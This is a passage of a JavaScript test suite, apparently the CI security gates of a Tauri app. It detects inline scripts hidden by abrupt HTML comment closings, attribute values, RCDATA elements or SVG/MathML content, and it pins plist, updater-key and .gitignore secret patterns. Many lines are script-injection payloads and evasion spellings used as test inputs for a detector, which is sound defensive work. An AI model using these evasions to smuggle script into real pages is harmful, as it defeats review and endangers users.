      'include!("checks.txt"); }',
    '#[cfg(not(test))] include!("checks.txt");',
    '#[cfg(not(test))] mod m { include!("main.rs"); }',
    '#[cfg_attr(all(), cfg_attr(windows, test))] fn x() {}',
    '#[cfg_attr(windows, cfg_attr(all(), cfg(test)))] ' +
      'mod tests { #[test] fn x() {} }',
    'macro_rules! log_line { ($($t:tt)*) => {} }',
    '// macro_rules! assert would shadow assert!\n' +
      '#[test]\nfn x() {}',
    // Round-21 controls: a macro merely containing a
    // banned name, and prose naming the spelling.
    'macro_rules! panic_handler { ($($t:tt)*) => {} }',
    '// macro_rules! panic would shadow panic!\n' +
      '#[test]\nfn x() {}'
  ]) {
    assert.deepEqual(rustDisableProblems('x.rs', prose), [],
      'Rust prose must not false-positive: ' + prose);
  }

  // Round-14: Rust #[test] floors — gutting lib.rs to a
  // token test, a new Rust file with no floor, and a
  // missing reviewed file all fail; counts at the floor
  // pass.
  const rustAtFloor = new Map(Object.entries(
    RUST_TEST_FLOORS).map(([file, floor]) => [
      file, '#[test]\nfn x() {}\n'.repeat(floor)]));
  assert.deepEqual(rustFloorProblems(rustAtFloor), [],
    'Rust counts at the floor must pass');
  const rustGutted = new Map(rustAtFloor);
  rustGutted.set('src-tauri/src/lib.rs',
    '#[test]\nfn x() {}\n');
  assert.ok(rustFloorProblems(rustGutted)
    .some((p) => p.includes('below the reviewed floor')),
    'gutted lib.rs must fail its Rust floor');
  const rustNew = new Map(rustAtFloor);
  rustNew.set('src-tauri/src/new.rs', '#[test]\nfn x() {}\n');
  assert.ok(rustFloorProblems(rustNew)
    .some((p) => p.includes('no reviewed Rust test floor')),
    'new Rust file without a floor must fail');
  const rustMissing = new Map(rustAtFloor);
  rustMissing.delete('src-tauri/src/cache.rs');
  assert.ok(rustFloorProblems(rustMissing).length > 0,
    'missing reviewed Rust file must fail');

  // Floors: a known file gutted to a token test fails.
  // Round-13 متوسط CI 6: round12-ci/round12-js
  // themselves have floors now, a file with no floor
  // fails instead of taking a token default, and
  // replacing assertions with tautologies keeps neither
  // the count nor a pass.
  assert.ok(floorProblems('logic.test.js',
    "test('x', () => { assert.ok(true); });").length > 0,
    'gutted known file must fail its floor');
  for (const name of ['round12-ci.test.js',
    'round12-js.test.js', 'round13-ci.test.js']) {
    assert.ok(ASSERT_FLOORS[name],
      name + ' must carry a reviewed floor');
    assert.ok(floorProblems(name,
      "test('x', () => { assert.ok(a); assert.ok(b); " +
      'assert.ok(c); });').length > 0,
      'gutted ' + name + ' stub must fail its floor');
  }
  assert.ok(floorProblems('round99-new.test.js',
    "test('x', () => { assert.ok(a); assert.ok(b); " +
    'assert.ok(c); });')
    .some((p) => p.includes('no reviewed assertion floor')),
    'new file without a floor entry must fail');
  // Tautology replacement at full count: 200 assert.ok(true)
  // in a known file still fails (meaningful count is 0
  // and tautologies are banned by name).
  const tautological = "test('x', () => {\n" +
    'assert.ok(true);\n'.repeat(200) + '});';
  const tautProblems = floorProblems('logic.test.js',
    tautological);
  assert.ok(tautProblems.some((p) =>
    p.includes('tautological')),
    'assert.ok(true) replacement must fail: ' +
    tautProblems.join('; '));
  assert.ok(tautProblems.some((p) =>
    p.includes('meaningful')),
    'tautologies must not count toward the floor');
  for (const taut of [
    "test('x', () => { assert.ok(1); });",
    "test('x', () => { assert.ok('yes'); });",
    "test('x', () => { assert.equal(a, a); });",
    "test('x', () => { assert.deepEqual([], []); });",
    // Round-14 بسيط CI.
    "test('x', () => { assert.ok(x === x); });",
    "test('x', () => { assert.ok(obj.prop === obj.prop); });",
    "test('x', () => { assert.ok(true || x); });",
    "test('x', () => { if (false) { assert.ok(a); } });",
    "test('x', () => { if (false) assert.ok(a); });",
    "function neverCalled() { assert.ok(a); }\n" +
      "test('x', () => { assert.ok(b); });",
    "const parked = () => { assert.ok(a); };\n" +
      "test('x', () => { assert.ok(b); });",
    // Round-15 بسيط CI: dead-code stuffing.
    "test('x', () => { return; assert.ok(a); });",
    "test('x', () => { false && assert.ok(a); });",
    "test('x', () => { true || assert.ok(a); });",
    "test('x', () => { if (!true) { assert.ok(a); } });",
    "test('x', () => { if (1 === 2) { assert.ok(a); } });",
    "test('x', () => { for (; false;) { assert.ok(a); } });",
    "test('x', () => { for (; false;) assert.ok(a); });",
    "function parked() { assert.ok(a); }\n" +
      "test('x', () => { if (false) { parked(); } " +
      "assert.ok(b); });",
    "function parked() { assert.ok(a); }\n" +
      "test('x', () => { return; parked(); });",
    "function inner() { assert.ok(a); }\n" +
      "function outer() { inner(); }\n" +
      "test('x', () => { assert.ok(b); });"
  ]) {
    assert.ok(floorProblems('logic.test.js', taut)
      .some((p) => p.includes('tautological')),
      'tautology must be named: ' + taut);
  }
  // Meaningful assertions at/above a small known floor
  // pass: version.test.js floor is the suite's smallest.
  const meaningful = "test('x', () => {\n" +
    'assert.ok(a > 0);\n'.repeat(20) +
    "});\ntest('y', () => { assert.equal(a, b); });";
  assert.deepEqual(
    floorProblems('version.test.js', meaningful), [],
    'meaningful assertions above the floor must pass');
  // A called helper's assertions are meaningful; a
  // regex foo.test( is not a test declaration.
  const calledHelper = 'function checkIt() {\n' +
    'assert.ok(a > 0);\n'.repeat(20) + '}\n' +
    "test('x', () => { checkIt(); " +
    'assert.ok(/x/.test(s)); });\n' +
    "test('y', () => { assert.equal(a, b); });";
  assert.deepEqual(
    floorProblems('version.test.js', calledHelper), [],
    'called-helper assertions must count');
  assert.equal(assertStats(
    "test('x', () => { assert.ok(re.test(s)); });").tests,
    1, 'foo.test( must not count as a test declaration');
  // Round-15: live code the dead analysis must spare —
  // a conditional return, a switch label after a jump,
  // the live branch of a constant if, a comparison
  // left side of &&, and a helper called live.
  for (const [live, meaningful, tautologies] of [
    ["test('x', () => { if (x) return; assert.ok(a); });", 1, 0],
    ["test('x', () => { switch (x) { case 1: return; " +
      "case 2: assert.ok(a); break; " +
      "default: assert.ok(b); } });", 2, 0],
    // The else assertion is dead by design; the live
    // branch still counts.
    ["test('x', () => { if (true) { assert.ok(a); } " +
      "else { assert.ok(b); } });", 1, 1],
    ["test('x', () => { const y = x === false && " +
      "assert.ok(a); assert.ok(y === undefined); });", 2, 0],
    ["function checkIt() { assert.ok(a); }\n" +
      "test('x', () => { checkIt(); });", 1, 0]
  ]) {
    assert.equal(assertStats(live).meaningful, meaningful,
      'live assertions must count: ' + live);
    assert.equal(assertStats(live).tautologies, tautologies,
      'tautology count drifted: ' + live);
  }
});


// ------------------------------------------------------------------
// CI 5: inline-HTML gate abrupt comment closings cannot defeat
// ------------------------------------------------------------------

// Round 11 stripped comments with /<!--[\s\S]*?-->/g.
// Browsers also end a comment at <!--> , <!---> and --!>,
// so <!--><script>… and <!-- --!><p onclick=…> were
// deleted from the scan while the browser parsed the
// markup as live. CSP blocks execution; this is the review
// gate. Round-13 متوسط CI 8: the stripper now tokenizes
// tags attribute-aware and honours RAWTEXT/RCDATA, so
// <!-- inside an attribute value or a textarea/title/
// script cannot start a fake comment that deletes live
// markup. Round-19 بسيط 1: inside foreign content
// (SVG/MathML) those RCDATA names are ordinary elements
// whose children are parsed as markup, and an SVG
// <script href> is a real load — blanking there hid the
// script from this gate. So blanking (RCDATA and
// <plaintext>) happens only outside foreign content,
// tracked as a stack of open svg/math elements (below).
// Same fixed stripper as tests/offline.test.js and
// tests/round16-contracts.test.js; keep the copies in
// sync.
function stripHtmlComments(html) {
  const problems = [];
  let out = '';
  let i = 0;
  const lower = html.toLowerCase();
  const RAWTEXT_KEEP = new Set(['script', 'style']);
  const RCDATA_BLANK = new Set([
    'textarea', 'title', 'xmp', 'iframe', 'noembed', 'noframes'
  ]);
  // Round 19: foreign-content roots. A stack (not a
  // bare depth count) so a mismatched </math> inside
  // <svg> cannot end foreign content early and let
  // RCDATA blanking hide a live script again.
  const FOREIGN_ROOTS = new Set(['svg', 'math']);
  const foreignStack = [];

  // Consume a tag starting at html[start] === '<' (start or
  // end tag), attribute-aware: a quoted value may contain
  // <!--, > and the other quote. Returns the index just
  // past '>', the lowercased tag name, whether it is an
  // end tag, and whether it carries the self-closing
  // flag ('/>' in tag position; a '/' inside an unquoted
  // attribute value belongs to the value and does not
  // set it). An unterminated quote/tag is a problem,
  // never a silent swallow.
  function parseTag(start) {
    let j = start + 1;
    let closing = false;
    if (html[j] === '/') { closing = true; j++; }
    const nameStart = j;
    while (j < html.length && !/[\s/>]/.test(html[j])) j++;
    const name = lower.slice(nameStart, j);
    while (j < html.length) {
      while (j < html.length && /\s/.test(html[j])) j++;
      if (j >= html.length) break;
      if (html[j] === '>') {
        return { end: j + 1, name, closing, selfClosing: false };
      }
      if (html[j] === '/') {
        if (html[j + 1] === '>') {
          return { end: j + 2, name, closing, selfClosing: true };
        }
        j++; // stray solidus: ignored, attributes follow
        continue;
      }
      // Attribute name: up to whitespace, '=', '>' or '/'.
      while (j < html.length && !/[\s=/>]/.test(html[j])) j++;
      while (j < html.length && /\s/.test(html[j])) j++;
      if (html[j] === '=') {
        j++;
        while (j < html.length && /\s/.test(html[j])) j++;
        const quote = html[j];
        if (quote === '"' || quote === "'") {
          const close = html.indexOf(quote, j + 1);
          if (close === -1) {
            problems.push('unterminated quoted attribute ' +
              'value in <' + name + '> at offset ' + start +
              ' — the rest of the document would be inside ' +
              'the tag to a browser');
            return { end: html.length, name, closing,
              selfClosing: false };
          }
          j = close + 1;
        } else {
          // Unquoted value: up to whitespace or '>' (a '/'
          // belongs to the value, per the tokenizer).
          while (j < html.length && !/[\s>]/.test(html[j])) j++;
        }
      }
    }
    problems.push('unterminated <' + name + '> tag at ' +
      'offset ' + start);
    return { end: html.length, name, closing,
      selfClosing: false };
  }

  while (i < html.length) {
    if (html.startsWith('<!--', i)) {
      // Comment in data state (round-12 abrupt closings).
      if (html.startsWith('<!-->', i)) { i += 5; continue; }
      if (html.startsWith('<!--->', i)) { i += 6; continue; }
      const normal = html.indexOf('-->', i + 4);
      const incorrect = html.indexOf('--!>', i + 4);
      let end = -1;
      let endLen = 0;
      if (normal !== -1 && (incorrect === -1 || normal < incorrect)) {
        end = normal;
        endLen = 3;
      } else if (incorrect !== -1) {
        end = incorrect;
        endLen = 4;
      }
      if (end === -1) {
        problems.push('unterminated HTML comment at offset ' +
          i + ' — the rest of the document would be ' +
          'comment to a browser and invisible to this scan');
        break;
      }
      i = end + endLen;
      continue;
    }
    const next = html[i + 1] || '';
    const afterSlash = html[i + 2] || '';
    if (html[i] === '<' &&
        (/[A-Za-z]/.test(next) ||
         (next === '/' && /[A-Za-z]/.test(afterSlash)))) {
      const tag = parseTag(i);
      out += html.slice(i, tag.end);
      i = tag.end;
      // Round 19: foreign content. inForeign is the
      // state the tag itself sits in, before it opens
      // or closes a root. A self-closing root (<svg/>)
      // is empty and opens nothing; a closing root
      // pops up to its matching open root, and a
      // closing root with no match is ignored (it
      // does not end foreign content a browser is
      // still inside). Roots inside comments,
      // attribute values and RAWTEXT/RCDATA content
      // never reach here, so they cannot pollute the
      // stack.
      const inForeign = foreignStack.length > 0;
      if (FOREIGN_ROOTS.has(tag.name)) {
        if (tag.closing) {
          const at = foreignStack.lastIndexOf(tag.name);
          if (at !== -1) foreignStack.length = at;
        } else if (!tag.selfClosing) {
          foreignStack.push(tag.name);
        }
      }
      if (!tag.closing && !inForeign &&
          tag.name === 'plaintext') {
        // Everything after <plaintext> is text. Inside
        // foreign content plaintext is an ordinary
        // element whose children are markup.
        out += html.slice(i).replace(/[^\n]/g, ' ');
        i = html.length;
      } else if (!tag.closing &&
          (RAWTEXT_KEEP.has(tag.name) ||
           (!inForeign && RCDATA_BLANK.has(tag.name)))) {
        // RCDATA blanking is HTML-namespace behaviour:
        // inside <svg>/<math> a title/textarea/... is
        // an element whose children are parsed, so its
        // content stays visible to the scan (a script
        // there is then read or rejected like any
        // other). RAWTEXT script/style content is kept
        // verbatim either way.
        // RAWTEXT/RCDATA: only the matching end tag is
        // markup; <!-- and other tags inside are content.
        const needle = '</' + tag.name;
        let contentEnd = -1;
        for (let at = lower.indexOf(needle, i); at !== -1;
             at = lower.indexOf(needle, at + 1)) {
          const boundary = html[at + needle.length] || '';
          if (boundary === '' || /[\s/>]/.test(boundary)) {
            contentEnd = at;
            break;
          }
        }
        if (contentEnd === -1) {
          problems.push('unterminated <' + tag.name +
            '> element — its content runs to EOF');
          contentEnd = html.length;
        }
        const content = html.slice(i, contentEnd);
        out += RAWTEXT_KEEP.has(tag.name)
          ? content
          : content.replace(/[^\n]/g, ' ');
        i = contentEnd;
      }
      continue;
    }
    if (html[i] === '<' &&
        (next === '!' || next === '?' || next === '/')) {
      // Doctype or bogus comment: consume to '>' quote-aware
      // and copy verbatim (fail closed).
      let j = i + 2;
      while (j < html.length && html[j] !== '>') {
        if (html[j] === '"' || html[j] === "'") {
          const close = html.indexOf(html[j], j + 1);
          j = close === -1 ? html.length : close + 1;
        } else {
          j++;
        }
      }
      const end = j < html.length ? j + 1 : j;
      out += html.slice(i, end);
      i = end;
      continue;
    }
    out += html[i];
    i++;
  }
  return { text: out, problems };
}

// Round-11 inline gate, with the fixed stripper.
function inlineHtmlProblems(file, html) {
  const stripped = stripHtmlComments(html);
  const problems = stripped.problems.map((p) => file + ': ' + p);
  const text = stripped.text;
  for (const m of text.matchAll(
      /<script\b([^>]*)>([\s\S]*?)<\/script\s*>/gi)) {
    const attrs = m[1];
    const body = m[2];
    const src = attrs.match(
      /(?<![-\w])src\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i);
    if (!src) {
      problems.push(file + ': <script> without src (inline ' +
        'script) is outside every JS scan');
    } else {
      const ref = src[1] ?? src[2] ?? src[3];
      if (/^(https?:)?\/\//i.test(ref) || /^(data|javascript):/i
          .test(ref)) {
        problems.push(file + ': script src is not a local ' +
          'file: ' + ref);
      }
    }
    if (body.trim() !== '') {
      problems.push(file + ': <script> has an inline body: ' +
        JSON.stringify(body.trim().slice(0, 60)));
    }
  }
  const opens = (text.match(/<script\b/gi) || []).length;
  const closes = (text.match(/<\/script\s*>/gi) || []).length;
  if (opens !== closes) {
    problems.push(file + ': unbalanced <script> tags (' +
      opens + ' open, ' + closes + ' close)');
  }
  if (/<style\b/i.test(text)) {
    problems.push(file + ': inline <style> element — styles ' +
      'belong in the reviewed .css files');
  }
  for (const m of text.matchAll(
      /(?<![-\w])(style|on[a-z]+)\s*=/gi)) {
    problems.push(file + ': inline ' + m[1].toLowerCase() +
      '= attribute is outside the JS/CSS scans');
  }
  if (/(?<![-\w])(?:href|src|action|formaction)\s*=\s*["']?\s*javascript:/i
      .test(text)) {
    problems.push(file + ': javascript: URL');
  }
  return problems;
}

test('HTML: no inline code, abrupt comments cannot hide it (CI 5)', () => {
  const htmlFiles = treeFiles().filter((f) =>
    f.startsWith('src/') && f.endsWith('.html'));
  assert.deepEqual(
    exactListProblems('HTML files under src/', htmlFiles,
      ['src/index.html', 'src/settings.html']), [],
    'a new HTML file is a new window surface; review it here');
  for (const file of htmlFiles) {
    assert.deepEqual(inlineHtmlProblems(file, read(file)), [],
      file + ' carries inline code/style');
  }
});

test('inline HTML gate catches abrupt-comment hiding (synthetic)', () => {
  const clean = '<script src="app.js"></script>' +
    '<link rel="stylesheet" href="styles.css">' +
    '<p class="x">hi</p>';
  assert.deepEqual(inlineHtmlProblems('x.html', clean), [],
    'external script + class must pass');
  assert.deepEqual(inlineHtmlProblems('x.html',
    '<!-- <script>alert(1)</script> -->' + clean), [],
    'genuinely commented-out script must not false-positive');
  assert.deepEqual(inlineHtmlProblems('x.html',
    '<!-- plain note -->' + clean), [],
    'normal comment must pass');
  for (const bad of [
    '<!--><script>alert(1)</script>',
    '<!---><script>alert(1)</script>',
    '<!-- --!><p onclick="evil()">x</p>',
    '<!-- note --!><style>.x{color:red}</style>',
    '<!--><p style="color:red">hi</p>',
    '<!-- a -- b --><button onclick="evil()">x</button>',
    '<!-- nested <!-- --> <script>alert(1)</script>',
    '<p>hi</p><!-- unterminated <script>alert(1)</script>',
    '<script>alert(1)</script>',
    '<p onclick="evil()">x</p>',
    // Round-13 متوسط CI 8: <!-- inside an attribute
    // value or RCDATA/RAWTEXT is not a comment.
    '<p title="<!--">x</p><script>alert(1)</script><!-- -->',
    "<p title='<!--'>x</p><p onclick=\"evil()\">y</p>",
    '<p title=<!-->x</p><p onclick="evil()">y</p>',
    '<p title="a > b <!--">x</p>' +
      '<p onclick="evil()">y</p><!-- -->',
    '<textarea><!--</textarea><script>alert(1)</script>',
    '<title>a <!-- b</title><p onclick="evil()">x</p>',
    '<script>var s = "<!--";</script>' +
      '<p onclick="evil()">x</p>'
  ]) {
    assert.ok(inlineHtmlProblems('x.html', bad).length > 0,
      'hidden inline spelling must fail: ' + bad);
  }
  // And the converse: a real comment after an attribute
  // <!-- still strips, RCDATA text is not markup.
  assert.deepEqual(inlineHtmlProblems('x.html',
    '<p title="<!--">x</p><!-- <script>alert(1)</script> -->' +
    clean), [],
    'commented script after attribute <!-- must pass');
  assert.deepEqual(inlineHtmlProblems('x.html',
    '<textarea><script>alert(1)</script></textarea>' +
    clean), [],
    'script text inside textarea must not false-positive');
});

// Round-19 بسيط 1: RCDATA names inside SVG/MathML are
// ordinary foreign elements — their children are markup
// and an SVG <script href> really loads — so blanking
// there hid the script from this gate. In this file's
// context the href form (no src) and an inline body are
// what inlineHtmlProblems flags; the src form is proven
// visible in the stripped text directly (the script-name
// allowlist gates own rejecting it).
test('inline HTML gate: RCDATA in foreign content hides nothing', () => {
  const clean = '<script src="app.js"></script>' +
    '<link rel="stylesheet" href="styles.css">' +
    '<p class="x">hi</p>';
  for (const name of [
    'title', 'textarea', 'xmp', 'iframe', 'noembed', 'noframes'
  ]) {
    const bad = '<svg><' + name +
      '><script href="evil.js"></script></' + name +
      '></svg>';
    assert.ok(inlineHtmlProblems('x.html', bad).length > 0,
      'foreign <' + name + '> must not hide a script: ' + bad);
    // Green control: the same element outside foreign
    // content is real RCDATA; script text stays blanked.
    assert.deepEqual(inlineHtmlProblems('x.html',
      '<' + name + '><script>alert(1)</script></' + name +
      '>' + clean), [],
      'ordinary <' + name + '> text must stay blanked');
  }
  for (const bad of [
    '<svg><title><script>alert(1)</script></title></svg>',
    '<math><title><script href="evil.js"></script>' +
      '</title></math>',
    '<math><textarea><script>alert(1)</script>' +
      '</textarea></math>',
    '<SVG><TITLE><SCRIPT HREF="evil.js"></SCRIPT>' +
      '</TITLE></SVG>',
    // Still foreign after the inner svg closes, after an
    // unmatched foreign end tag, and when never closed.
    '<svg><svg></svg><title>' +
      '<script href="evil.js"></script></title></svg>',
    '<svg></math><title>' +
      '<script href="evil.js"></script></title></svg>',
    '<svg><title><script href="evil.js"></script></title>',
    // </svg> inside an attribute value or a comment does
    // not close the foreign element.
    '<svg><path d="</svg>"/><title>' +
      '<script href="evil.js"></script></title></svg>',
    '<svg><!-- </svg> --><title>' +
      '<script href="evil.js"></script></title></svg>',
    // <plaintext> inside foreign content is an ordinary
    // element too; blanking the rest hid the script.
    '<svg><plaintext><script href="evil.js"></script>' +
      '</plaintext></svg>',
    '<svg><title><p onclick="evil()">x</p></title></svg>'
  ]) {
    assert.ok(inlineHtmlProblems('x.html', bad).length > 0,
      'foreign-hidden inline spelling must fail: ' + bad);
  }
  // The src form is no longer blanked either: it reaches
  // the scan verbatim instead of vanishing.
  for (const html of [
    '<svg><title><script src="evil.js"></script>' +
      '</title></svg>',
    '<math><title><script src="evil.js"></script>' +
      '</title></math>'
  ]) {
    const stripped = stripHtmlComments(html);
    assert.deepEqual(stripped.problems, [],
      'stripper must not invent problems: ' + html);
    assert.ok(stripped.text.includes(
      '<script src="evil.js">'),
      'foreign script must stay visible: ' + html);
  }
  assert.ok(!stripHtmlComments(
    '<textarea><script>alert(1)</script></textarea>')
    .text.includes('<script>'),
    'ordinary textarea content must stay blanked');
  // Green controls: legitimate foreign content and
  // RCDATA after foreign content closes (or self-closes)
  // must keep passing.
  for (const good of [
    '<svg viewBox="0 0 24 24" aria-hidden="true">' +
      '<title>Settings</title>' +
      '<path d="M0 0h24v24H0z"/></svg>',
    '<svg><title>&lt;script&gt;</title></svg>',
    '<math><mi>x</mi><mo>+</mo><mn>1</mn></math>',
    '<svg><path d="M0 0"/></svg>' +
      '<textarea><script>alert(1)</script></textarea>',
    '<math><mi>x</mi></math>' +
      '<title><script>alert(1)</script></title>',
    '<svg/><math/>' +
      '<textarea><script>alert(1)</script></textarea>',
    '<svg><math></math></svg>' +
      '<title><script>alert(1)</script></title>',
    // <svg> inside RCDATA text or an attribute value
    // opens no foreign content.
    '<textarea><svg></textarea>' +
      '<title><script>alert(1)</script></title>',
    '<p title="<svg>">x</p>' +
      '<textarea><script>alert(1)</script></textarea>'
  ]) {
    assert.deepEqual(
      inlineHtmlProblems('x.html', good + clean), [],
      'legitimate markup must pass: ' + good);
  }
  assert.deepEqual(inlineHtmlProblems('x.html',
    '<plaintext><script>alert(1)</script>'), [],
    'ordinary plaintext text must stay blanked');
});

// ------------------------------------------------------------------
// CI 6: JSON5 / plist surface (content pins; inventory above)
// ------------------------------------------------------------------

// The round-11 surface regex accepted json|toml only:
// tauri.conf.json5 / tauri.windows.conf.json5 passed (the
// CLI may read them when config-json5 is enabled), the
// existing Info.plist content was read by no gate, and a
// new entitlements.plist appeared in no inventory although
// plist keys merge into the bundle and win. The inventory
// rules above forbid every .json5 and every plist except
// src-tauri/Info.plist; here its content is pinned whole.
test('Info.plist content pinned; no json5/entitlements (CI 6)', () => {
  assert.equal(read('src-tauri/Info.plist'), EXPECTED_INFO_PLIST,
    'Info.plist drifted from the reviewed literal — its ' +
    'keys win in the macOS bundle; review the change here');
  const files = treeFiles();
  assert.deepEqual(
    files.filter((f) => /\.json5$/i.test(f)), [],
    'a .json5 config is unreviewed Tauri surface');
  assert.deepEqual(
    exactListProblems('plist files in the tree',
      files.filter((f) => /\.plist$/i.test(f)),
      ['src-tauri/Info.plist']),
    [], 'plist inventory drifted');
});

test('plist/json5 gate catches new bundle surface (synthetic)', () => {
  const clean = ['src-tauri/Info.plist', 'src-tauri/tauri.conf.json'];
  assert.deepEqual(toolingProblems(clean), [],
    'reviewed plist must pass');
  for (const extra of [
    'src-tauri/tauri.conf.json5',
    'src-tauri/tauri.windows.conf.json5',
    'src-tauri/entitlements.plist',
    'src-tauri/macos/entitlements.plist',
    'src-tauri/extra.plist'
  ]) {
    assert.ok(toolingProblems([...clean, extra]).length > 0,
      'new bundle surface must fail: ' + extra);
  }
  assert.notEqual(
    EXPECTED_INFO_PLIST.replace('NSLocationWhenInUseUsageDescription',
      'NSCameraUsageDescription'),
    EXPECTED_INFO_PLIST,
    'mutated plist literal must differ (pin is exact)');
});


// ------------------------------------------------------------------
// بسائط CI: FUNDING / CODEOWNERS / pubkey literals
// ------------------------------------------------------------------

test('FUNDING.yml, CODEOWNERS and updater pubkey pinned (بسائط CI)', () => {
  assert.equal(read('.github/FUNDING.yml'), EXPECTED_FUNDING,
    'FUNDING.yml drifted — the sponsor destination is ' +
    'reviewed surface');
  assert.equal(read('CODEOWNERS'), EXPECTED_CODEOWNERS,
    'CODEOWNERS drifted — review ownership changes here');
  const pubkey = tauriConf && tauriConf.plugins &&
    tauriConf.plugins.updater && tauriConf.plugins.updater.pubkey;
  assert.equal(pubkey, EXPECTED_PUBKEY,
    'updater pubkey drifted from the reviewed literal — ' +
    'a swapped key silently re-roots update trust');
});

test('literal pins are exact (synthetic)', () => {
  assert.notEqual(EXPECTED_FUNDING.replace('el3ssal', 'evil'),
    EXPECTED_FUNDING, 'funding mutation must differ');
  assert.notEqual(EXPECTED_CODEOWNERS.replace('@el3ssal', '@evil'),
    EXPECTED_CODEOWNERS, 'codeowners mutation must differ');
  const mutated = EXPECTED_PUBKEY.slice(0, -4) + 'AAAA';
  assert.notEqual(mutated, EXPECTED_PUBKEY,
    'pubkey mutation must differ');
});

// ------------------------------------------------------------------
// بسائط CI: .gitignore covers key names outside old patterns
// ------------------------------------------------------------------

// *.key/*.pem/.env* were required (round 11), but a key
// saved as prod.env or signing-key.txt matched nothing and
// a stray `git add .` would commit it. The new patterns
// are required lines, and a small gitignore-subset matcher
// proves they catch the names without swallowing any file
// that exists in the tree today.
const GITIGNORE_REQUIRED_12 = [
  '*.env', '*.env.*', '*.key.*', '*signing-key*',
  '*private-key*', '*api-key*', '*apikey*', '*.secret',
  '*secret*.txt', '*secret*.json', '*credentials*.json',
  '*.token', '*.p8'
];

// Subset matcher: patterns without a slash match the
// basename at any depth; patterns with a slash match the
// repo-relative path; * and ? do not cross '/'; a
// trailing '/' matches a directory prefix. Enough for the
// patterns this repo uses; anything fancier fails the
// exact-line requirement above first.
//
// Round-13 (مشتبه آمن): character classes are understood
// ([abc], [a-z], [!a-z], []a] with a literal ] first,
// backslash escapes) instead of being matched as literal
// brackets — a class pattern could previously swallow or
// spare files opposite to git while this gate vouched
// for it. Malformed or unsupported spellings (unterminated
// class, POSIX [[:alpha:]] classes, trailing backslash)
// throw, and gitignoreProblems12 turns that into an
// explicit problem: the matcher refuses what it cannot
// evaluate exactly.
function gitignoreGlob(g) {
  let re = '^';
  for (let i = 0; i < g.length; i++) {
    const c = g[i];
    if (c === '*') {
      re += '[^/]*';
    } else if (c === '?') {
      re += '[^/]';
    } else if (c === '\\') {
      if (i + 1 >= g.length) {
        throw new Error('trailing backslash in pattern ' +
          JSON.stringify(g));
      }
      re += g[++i].replace(/[.+^${}()|[\]\\]/g, '\\$&');
    } else if (c === '[') {
      let j = i + 1;
      let negated = false;
      if (g[j] === '!' || g[j] === '^') {
        negated = true;
        j++;
      }
      let body = '';
      if (g[j] === ']') { body += '\\]'; j++; } // literal ] first
      let closed = false;
      for (; j < g.length; j++) {
        if (g[j] === '\\' && j + 1 < g.length) {
          body += g[++j].replace(/[\]\\^-]/g, '\\$&');
        } else if (g[j] === ']') {
          closed = true;
          break;
        } else if (g[j] === '[' && g[j + 1] === ':') {
          throw new Error('POSIX character class in ' +
            'pattern ' + JSON.stringify(g) +
            ' is unsupported by this matcher');
        } else {
          body += g[j] === '^' ? '\\^' : g[j];
        }
      }
      if (!closed || body === '') {
        throw new Error('unterminated character class in ' +
          'pattern ' + JSON.stringify(g));
      }
      // A negated class never matches the path separator.
      re += '[' + (negated ? '^' : '') + body +
        (negated ? '/' : '') + ']';
      i = j;
    } else {
      re += c.replace(/[.+^${}()|[\]\\]/g, '\\$&');
    }
  }
  return new RegExp(re + '$');
}

function gitignoreMatch(pattern, relPath) {
  let pat = pattern;
  const dirOnly = pat.endsWith('/');
  if (dirOnly) pat = pat.slice(0, -1);
  const glob = gitignoreGlob;
  if (dirOnly) {
    // Directory pattern: matches a directory segment (any
    // depth when slashless, root-relative prefix otherwise)
    // with the file under it.
    const segments = relPath.split('/');
    if (!pat.includes('/')) {
      const re = glob(pat);
      return segments.slice(0, -1).some((seg) => re.test(seg));
    }
    const patSegs = pat.split('/');
    if (segments.length <= patSegs.length) return false;
    return patSegs.every((g, i) => glob(g).test(segments[i]));
  }
  const target = pat.includes('/')
    ? relPath : relPath.split('/').pop();
  return glob(pat).test(target);
}

function gitignoreProblems12(rootText, existingFiles) {
  const problems = [];
  const lines = rootText.split('\n');
  for (const pattern of GITIGNORE_REQUIRED_12) {
    if (!lines.includes(pattern)) {
      problems.push('.gitignore must cover ' + pattern +
        ' as an exact line (round-12 بسائط CI)');
    }
  }
  const patterns = lines.filter((l) =>
    l.trim() !== '' && !l.startsWith('#'));
  // Every pattern must be evaluable by the matcher, even
  // one that happens to match no existing file: an
  // unsupported spelling is refused explicitly, never
  // vouched for (round-13 character classes).
  const usable = [];
  for (const pattern of patterns) {
    try {
      gitignoreMatch(pattern, 'probe/file.txt');
      usable.push(pattern);
    } catch (err) {
      problems.push('.gitignore pattern ' +
        JSON.stringify(pattern) + ' is unsupported by ' +
        'the gate matcher (' + err.message + ') — rewrite ' +
        'it in the supported subset or extend the matcher ' +
        'with mutation tests');
    }
  }
  for (const file of existingFiles) {
    for (const pattern of usable) {
      if (gitignoreMatch(pattern, file)) {
        problems.push('.gitignore pattern ' +
          JSON.stringify(pattern) + ' swallows existing ' +
          'file ' + file + ' — it would silently never ' +
          'be committed');
      }
    }
  }
  return problems;
}

test('.gitignore catches stray key names, swallows nothing (بسائط CI)', () => {
  assert.deepEqual(
    gitignoreProblems12(read('.gitignore'), treeFiles()), [],
    '.gitignore round-12 surface drifted');
  const patterns = read('.gitignore').split('\n')
    .filter((l) => l.trim() !== '' && !l.startsWith('#'));
  const ignored = (name) =>
    patterns.some((p) => gitignoreMatch(p, name));
  for (const name of [
    'prod.env', 'signing-key.txt', 'my-signing-key.pem',
    'private-key.txt', 'api-key.txt', 'apikey.json',
    'prod.env.local', 'updater.key.bak', 'app.secret',
    'client-secret.txt', 'google-credentials.json',
    'auth.token', 'AuthKey.p8', '.env', '.env.local',
    'src-tauri/signing-key.txt', 'nested/prod.env'
  ]) {
    assert.ok(ignored(name),
      'stray key name must be ignored: ' + name);
  }
  for (const name of [
    'package.json', 'src-tauri/Cargo.toml', 'README.md',
    'SECURITY.md', 'src/app.js', 'src/i18n.js',
    'tests/fixtures-aladhan.json', 'src-tauri/Info.plist',
    'src-tauri/tauri.conf.json', 'MASTER.md', 'LICENSE',
    'assets/icon-source.png'
  ]) {
    assert.ok(!ignored(name),
      'legitimate file must not be ignored: ' + name);
  }
});

test('gitignore gate catches dropped pattern / overreach (synthetic)', () => {
  const clean = GITIGNORE_REQUIRED_12.join('\n') + '\n';
  assert.deepEqual(gitignoreProblems12(clean, ['README.md']), [],
    'synthetic clean surface must pass');
  for (const pattern of ['*.env', '*signing-key*']) {
    assert.ok(gitignoreProblems12(
      clean.replace(pattern + '\n', ''), [])
      .some((p) => p.includes(pattern)),
